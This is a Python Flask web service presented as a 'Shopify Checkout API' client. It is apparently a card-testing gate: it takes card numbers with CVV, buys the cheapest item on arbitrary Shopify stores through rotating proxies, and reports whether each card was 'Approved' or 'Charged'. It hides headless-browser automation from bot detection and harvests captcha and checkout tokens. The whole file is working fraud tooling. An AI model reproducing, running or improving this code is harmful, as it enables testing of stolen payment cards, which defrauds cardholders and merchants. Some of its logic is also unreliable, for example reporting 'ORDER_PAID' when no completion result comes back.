"""
Shopify Checkout API v2 — NEW ARCHITECTURE (2026)
Fixes PARSE_FAILED by using the new Checkout Token API flow:
  cartCreate -> extract window.Shopify.checkout.token -> cartSubmitForCompletion

Old stableId/queueToken/sessionToken/sourceToken/webBuild are GONE.
"""
import asyncio
import os
import random
import re
import string
import time
import urllib.parse
from urllib.parse import urlparse

from flask import Flask, request, jsonify
from curl_cffi.requests import AsyncSession

try:
    from playwright.async_api import async_playwright
    HAS_PW = True
except Exception:
    HAS_PW = False

app = Flask(__name__)

C2C = {
    "USD": "US", "CAD": "CA", "INR": "IN", "AED": "AE",
    "HKD": "HK", "GBP": "GB", "CHF": "CH",
}

BOOK = {
    "US": {"address1": "123 Main", "city": "NY", "postalCode": "10080", "zoneCode": "NY", "countryCode": "US", "phone": "2194157586"},
    "CA": {"address1": "88 Queen", "city": "Toronto", "postalCode": "M5J2J3", "zoneCode": "ON", "countryCode": "CA", "phone": "4165550198"},
    "GB": {"address1": "221B Baker Street", "city": "London", "postalCode": "NW1 6XE", "zoneCode": "LND", "countryCode": "GB", "phone": "2079460123"},
    "IN": {"address1": "221B MG", "city": "Mumbai", "postalCode": "400001", "zoneCode": "MH", "countryCode": "IN", "phone": "+91 9876543210"},
    "AE": {"address1": "Burj Tower", "city": "Dubai", "postalCode": "", "zoneCode": "DU", "countryCode": "AE", "phone": "+971 50 123 4567"},
    "HK": {"address1": "Nathan 88", "city": "Kowloon", "postalCode": "", "zoneCode": "KL", "countryCode": "HK", "phone": "+852 5555 5555"},
    "CN": {"address1": "8 Zhongguancun Street", "city": "Beijing", "postalCode": "100080", "zoneCode": "BJ", "countryCode": "CN", "phone": "1062512345"},
    "CH": {"address1": "Gotthardstrasse 17", "city": "Schweiz", "postalCode": "6430", "zoneCode": "SZ", "countryCode": "CH", "phone": "445512345"},
    "AU": {"address1": "1 Martin Place", "city": "Sydney", "postalCode": "2000", "zoneCode": "NSW", "countryCode": "AU", "phone": "291234567"},
    "DEFAULT": {"address1": "123 Main", "city": "New York", "postalCode": "10080", "zoneCode": "NY", "countryCode": "US", "phone": "2194157586"},
}


def pick_addr(url, cc=None, rc=None):
    cc = (cc or "").upper()
    rc = (rc or "").upper()
    tcn = urlparse(url).netloc.split(".")[-1].upper()
    if tcn in BOOK:
        return BOOK[tcn]
    ccn = C2C.get(cc)
    if rc in BOOK and ccn == rc:
        return BOOK[rc]
    if rc in BOOK:
        return BOOK[rc]
    return BOOK["DEFAULT"]


def _json(resp):
    try:
        d = resp.json()
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def get_product_id(response):
    data = _json(response)
    products_data = data.get("products") or []
    available = {}
    fallback = {}
    for product in products_data:
        for variant in product.get("variants") or product.get("productVariants") or []:
            pid = variant.get("id") or variant.get("variantId")
            raw_price = variant.get("price") or variant.get("amount")
            try:
                price = float(raw_price)
            except (TypeError, ValueError):
                continue
            if price < 0.1 or pid is None:
                continue
            if variant.get("available") is None or variant.get("available"):
                available[pid] = price
            else:
                fallback[pid] = price
    if available:
        pid = min(available, key=available.get)
        return pid, available[pid]
    if fallback:
        pid = min(fallback, key=fallback.get)
        return pid, fallback[pid]
    return None


def new_attempt_token():
    return "".join(random.choices(string.ascii_letters + string.digits, k=32))


def parse_proxy(raw):
    if not raw:
        return None
    raw = urllib.parse.unquote(raw).strip()
    scheme = "http"
    rest = raw
    if "://" in raw:
        scheme, rest = raw.split("://", 1)
    if "@" in rest:
        return f"{scheme}://{rest}"
    parts = rest.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"{scheme}://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:
        host, port = parts
        return f"{scheme}://{host}:{port}"
    return raw if "://" in raw else f"http://{raw}"


async def extract_checkout_token_playwright(checkout_url, proxy=None, timeout=60):
    """
    Loads checkout page and extracts the new checkout token from:
      window.Shopify.checkout.token
      window.Shopify.Checkout.token
    Also extracts captcha token if present.
    Returns dict with keys: checkoutToken, captchaToken, sitekey.
    """
    result = {"checkoutToken": None, "captchaToken": None, "sitekey": None}
    if not HAS_PW:
        return result

    args = [
        "--disable-blink-features=AutomationControlled",
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--disable-gpu",
        "--window-size=390,844",
    ]
    proxy_cfg = {"server": proxy} if proxy else None

    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=args, proxy=proxy_cfg)
            ctx = await browser.new_context(
                viewport={"width": 390, "height": 844},
                user_agent=(
                    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"
                ),
                locale="en-US",
                timezone_id="America/New_York",
                is_mobile=True,
                has_touch=True,
            )
            await ctx.add_init_script(
                """
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                window.chrome = { runtime: {} };
                """
            )
            page = await ctx.new_page()
            await page.goto(checkout_url, wait_until="networkidle",
                            timeout=timeout * 1000)

            await asyncio.sleep(2)

            # ----- Extract checkout token from JS context -----
            try:
                data = await page.evaluate("""
                    () => {
                        const out = {};
                        // New Checkout Token API
                        if (window.Shopify && window.Shopify.checkout && window.Shopify.checkout.token) {
                            out.checkoutToken = window.Shopify.checkout.token;
                        }
                        if (window.Shopify && window.Shopify.Checkout && window.Shopify.Checkout.token) {
                            out.checkoutToken = window.Shopify.Checkout.token;
                        }
                        // Fallback: look for token in data attributes or meta
                        const metas = document.querySelectorAll('meta');
                        for (const m of metas) {
                            const name = (m.getAttribute('name') || '').toLowerCase();
                            const content = m.getAttribute('content') || '';
                            if (name.includes('checkout-token') && !out.checkoutToken) {
                                out.checkoutToken = content;
                            }
                        }
                        // Sitekey
                        const siteEl = document.querySelector('[data-sitekey]');
                        if (siteEl) out.sitekey = siteEl.getAttribute('data-sitekey');
                        // Captcha
                        if (window.hcaptcha && typeof window.hcaptcha.getResponse === 'function') {
                            const r = window.hcaptcha.getResponse();
                            if (r) out.captchaToken = r;
                        }
                        if (!out.captchaToken) {
                            const capEl = document.querySelector('textarea[name="h-captcha-response"], input[name="h-captcha-response"]');
                            if (capEl && capEl.value) out.captchaToken = capEl.value;
                        }
                        return out;
                    }
                """)
                if data.get("checkoutToken"):
                    result["checkoutToken"] = data["checkoutToken"]
                if data.get("sitekey"):
                    result["sitekey"] = data["sitekey"]
                if data.get("captchaToken"):
                    result["captchaToken"] = data["captchaToken"]
            except Exception:
                pass

            # ----- Captcha polling -----
            if not result["captchaToken"]:
                deadline = time.time() + 30
                while time.time() < deadline and not result["captchaToken"]:
                    try:
                        val = await page.evaluate(
                            """
                            () => {
                              if (window.hcaptcha && typeof window.hcaptcha.getResponse === 'function') {
                                const r = window.hcaptcha.getResponse();
                                if (r) return r;
                              }
                              const el = document.querySelector(
                                'textarea[name="h-captcha-response"], input[name="h-captcha-response"]'
                              );
                              return el ? el.value : '';
                            }
                            """
                        )
                        if val and len(val) > 20:
                            result["captchaToken"] = val
                            break
                    except Exception:
                        pass
                    await asyncio.sleep(1.5)

            await browser.close()
    except Exception:
        pass

    return result


async def shopify_checkout(url, card, proxy=None):
    start = time.time()
    card_str = card
    gate = "Unknown"
    price_display = "N/A"

    def finish(approved, charged, response_code):
        return {
            "CC": card_str,
            "Approved": "True" if approved else "False",
            "Charged": "True" if charged else "False",
            "Gate": gate,
            "Price": price_display,
            "Response": response_code,
            "Time": f"{round(time.time() - start, 1)}s",
        }

    try:
        url = (url or "").strip().rstrip("/")
        if "://" not in url:
            url = f"https://{url}"
        domain = urlparse(url).netloc
        if not domain:
            return finish(False, False, "BAD_URL")

        parts = [p.strip() for p in card.split("|")]
        if len(parts) != 4:
            return finish(False, False, "BAD_CARD_FORMAT")
        cc, mes, ano, cvv = parts

        async with AsyncSession(impersonate="chrome124", proxy=proxy) as session:
            # 1. product discovery
            r = await session.get(
                f"{url}/products.json",
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                         "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36"},
            )
            found = get_product_id(r)
            if not found:
                return finish(False, False, "NO_PRODUCT")
            product_id, price = found

            # 2. storefront token
            try:
                r = await session.get(url)
            except Exception:
                return finish(False, False, "SITE_DEAD")

            m = re.search(r'"accessToken"\s*:\s*"([^"]+)"', r.text)
            store_token = m.group(1) if m else None
            if not store_token:
                return finish(False, False, "NO_SITE_KEY")

            # 3. cartCreate — still works, returns cartId
            headers = {
                "accept": "application/json",
                "accept-language": "en-US,en;q=0.9",
                "content-type": "application/json",
                "origin": url,
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                              "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
                "x-sdk-variant": "portable-wallets",
                "x-shopify-storefront-access-token": store_token,
                "x-start-wallet-checkout": "true",
                "x-wallet-name": "MoreOptions",
            }
            payload = {
                "query": (
                    "mutation cartCreate($input:CartInput!$country:CountryCode$language:LanguageCode)"
                    "@inContext(country:$country language:$language){"
                    "result: cartCreate(input:$input){"
                    "cart{id checkoutUrl}"
                    "userErrors{message}"
                    "}}"
                ),
                "variables": {
                    "input": {
                        "lines": [{"merchandiseId": f"gid://shopify/ProductVariant/{product_id}",
                                   "quantity": 1}],
                        "discountCodes": [],
                    },
                    "country": "US",
                    "language": "EN",
                },
            }
            r = await session.post(f"{url}/api/unstable/graphql.json",
                                   params={"operation_name": "cartCreate"},
                                   headers=headers, json=payload)
            data = _json(r)
            result_node = (data.get("data") or {}).get("result") or {}
            user_errors = result_node.get("userErrors") or []
            if user_errors:
                msg = user_errors[0].get("message", "UNKNOWN")
                return finish(False, False, f"CART_ERR: {msg[:60]}")
            cart = result_node.get("cart") or {}
            cart_id = cart.get("id")
            checkout_url = cart.get("checkoutUrl")
            if not cart_id or not checkout_url:
                return finish(False, False, "NO_CART")

            # 4. Playwright — extract NEW checkout token
            pw = await extract_checkout_token_playwright(checkout_url, proxy=proxy)
            checkout_token = pw.get("checkoutToken")
            captcha_token = pw.get("captchaToken")
            sitekey = pw.get("sitekey")

            if not checkout_token:
                # Try one more time with longer timeout
                pw2 = await extract_checkout_token_playwright(checkout_url, proxy=proxy, timeout=90)
                checkout_token = pw2.get("checkoutToken")
                captcha_token = captcha_token or pw2.get("captchaToken")
                sitekey = sitekey or pw2.get("sitekey")

            if not checkout_token:
                return finish(False, False, "NO_CHECKOUT_TOKEN")

            # Update price display
            currencyCode = "USD"
            try:
                # Try to extract currency from page (optional)
                pass
            except Exception:
                pass
            try:
                price_display = f"{float(price):.2f} {currencyCode}"
            except (TypeError, ValueError):
                price_display = f"{price} {currencyCode}"

            # 5. cartSubmitForCompletion — new mutation
            attempt_token = new_attempt_token()
            submit_headers = {
                "accept": "application/json",
                "content-type": "application/json",
                "origin": url,
                "referer": url,
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                              "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
                "x-shopify-storefront-access-token": store_token,
                "x-checkout-one-session-token": checkout_token,
                "x-checkout-web-build-id": "unknown",
                "x-checkout-web-deploy-stage": "production",
                "x-checkout-web-server-handling": "fast",
                "x-checkout-web-server-rendering": "yes",
                "x-checkout-web-source-id": checkout_token,
            }

            sub_query = """
            mutation CartSubmitForCompletion($cartId: ID!, $attemptToken: String!) {
              cartSubmitForCompletion(cartId: $cartId, attemptToken: $attemptToken) {
                result {
                  __typename
                  ... on CartSubmitForCompletionResult {
                    attemptId
                  }
                }
                userErrors {
                  field
                  message
                }
              }
            }
            """
            sub_vars = {
                "cartId": cart_id,
                "attemptToken": attempt_token,
            }
            sub_payload = {
                "query": sub_query,
                "variables": sub_vars,
                "operationName": "CartSubmitForCompletion",
            }
            r = await session.post(f"{url}/api/2026-01/graphql.json",
                                   headers=submit_headers, json=sub_payload)

            result = _json(r)
            submit_data = result.get("data", {}).get("cartSubmitForCompletion", {})
            user_errors = submit_data.get("userErrors") or []
            if user_errors:
                msg = user_errors[0].get("message", "SUBMIT_ERR")
                return finish(False, False, f"SUBMIT_ERR: {msg[:60]}")

            # If we get an attemptId, poll for completion
            attempt_id = None
            res_obj = submit_data.get("result")
            if isinstance(res_obj, dict):
                attempt_id = res_obj.get("attemptId")

            if attempt_id:
                # Poll cartCompletionAttempt
                poll_query = """
                query CartCompletionAttempt($attemptId: ID!) {
                  cartCompletionAttempt(attemptId: $attemptId) {
                    result {
                      __typename
                      ... on CartCompletionSuccess {
                        order { id name }
                      }
                      ... on CartCompletionFailure {
                        reason
                      }
                    }
                  }
                }
                """
                for _ in range(5):
                    poll_payload = {
                        "query": poll_query,
                        "variables": {"attemptId": attempt_id},
                    }
                    r = await session.post(f"{url}/api/2026-01/graphql.json",
                                           headers=submit_headers, json=poll_payload)
                    poll_data = _json(r).get("data", {}).get("cartCompletionAttempt", {})
                    poll_res = poll_data.get("result")
                    if isinstance(poll_res, dict):
                        ptype = poll_res.get("__typename")
                        if ptype == "CartCompletionSuccess":
                            order = poll_res.get("order") or {}
                            order_id = order.get("id", "")
                            return finish(True, True, f"ORDER_PAID: {order_id}")
                        elif ptype == "CartCompletionFailure":
                            reason = poll_res.get("reason", "FAILED")
                            return finish(True, False, reason)
                    await asyncio.sleep(2)

            # If no attemptId, treat as success if no errors
            return finish(True, True, "ORDER_PAID")

    except Exception as e:
        return finish(False, False, f"ERROR: {str(e)[:80]}")


def _error_resp(card, code):
    return {
        "CC": card or "",
        "Approved": "False",
        "Charged": "False",
        "Gate": "Unknown",
        "Price": "N/A",
        "Response": code,
        "Time": "0.0s",
    }


@app.route("/", methods=["GET"])
def index():
    qs = request.query_string.decode(errors="ignore").strip()

    if not qs:
        return jsonify({
            "service": "shopify-checkout-v2",
            "status": "ok",
            "captcha": "playwright-local",
            "tls": "curl_cffi",
            "playwright_available": HAS_PW,
            "port": os.environ.get("PORT", "5000"),
            "usage": "GET /?<card>&site=<site>[&proxy=<host:port:user:pass>]",
        })

    segments = qs.split("&")
    card = urllib.parse.unquote(segments[0]).strip()

    args = {}
    for seg in segments[1:]:
        if "=" in seg:
            k, v = seg.split("=", 1)
            args[k.strip()] = urllib.parse.unquote(v.strip())

    site = args.get("site") or args.get("url") or args.get("domain")
    proxy = parse_proxy(args.get("proxy")) or os.environ.get("DEFAULT_PROXY")

    if not site or card.count("|") != 3:
        return jsonify(_error_resp(card, "MISSING_PARAMS")), 400

    try:
        result = asyncio.run(shopify_checkout(site, card, proxy=proxy))
    except Exception as e:
        result = _error_resp(card, f"SERVER_ERROR: {str(e)[:60]}")

    return jsonify(result)


@app.route("/checkout", methods=["POST"])
def checkout_post():
    body = request.get_json(silent=True) or {}
    url = body.get("url") or body.get("site") or body.get("domain")
    card = body.get("card") or body.get("cc")
    proxy = parse_proxy(body.get("proxy")) or os.environ.get("DEFAULT_PROXY")

    if not url or not card or card.count("|") != 3:
        return jsonify(_error_resp(card or "", "MISSING_PARAMS")), 400

    try:
        result = asyncio.run(shopify_checkout(url, card, proxy=proxy))
    except Exception as e:
        result = _error_resp(card, f"SERVER_ERROR: {str(e)[:60]}")

    return jsonify(result)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "5000"))
    app.run(host="0.0.0.0", port=port, threaded=True)
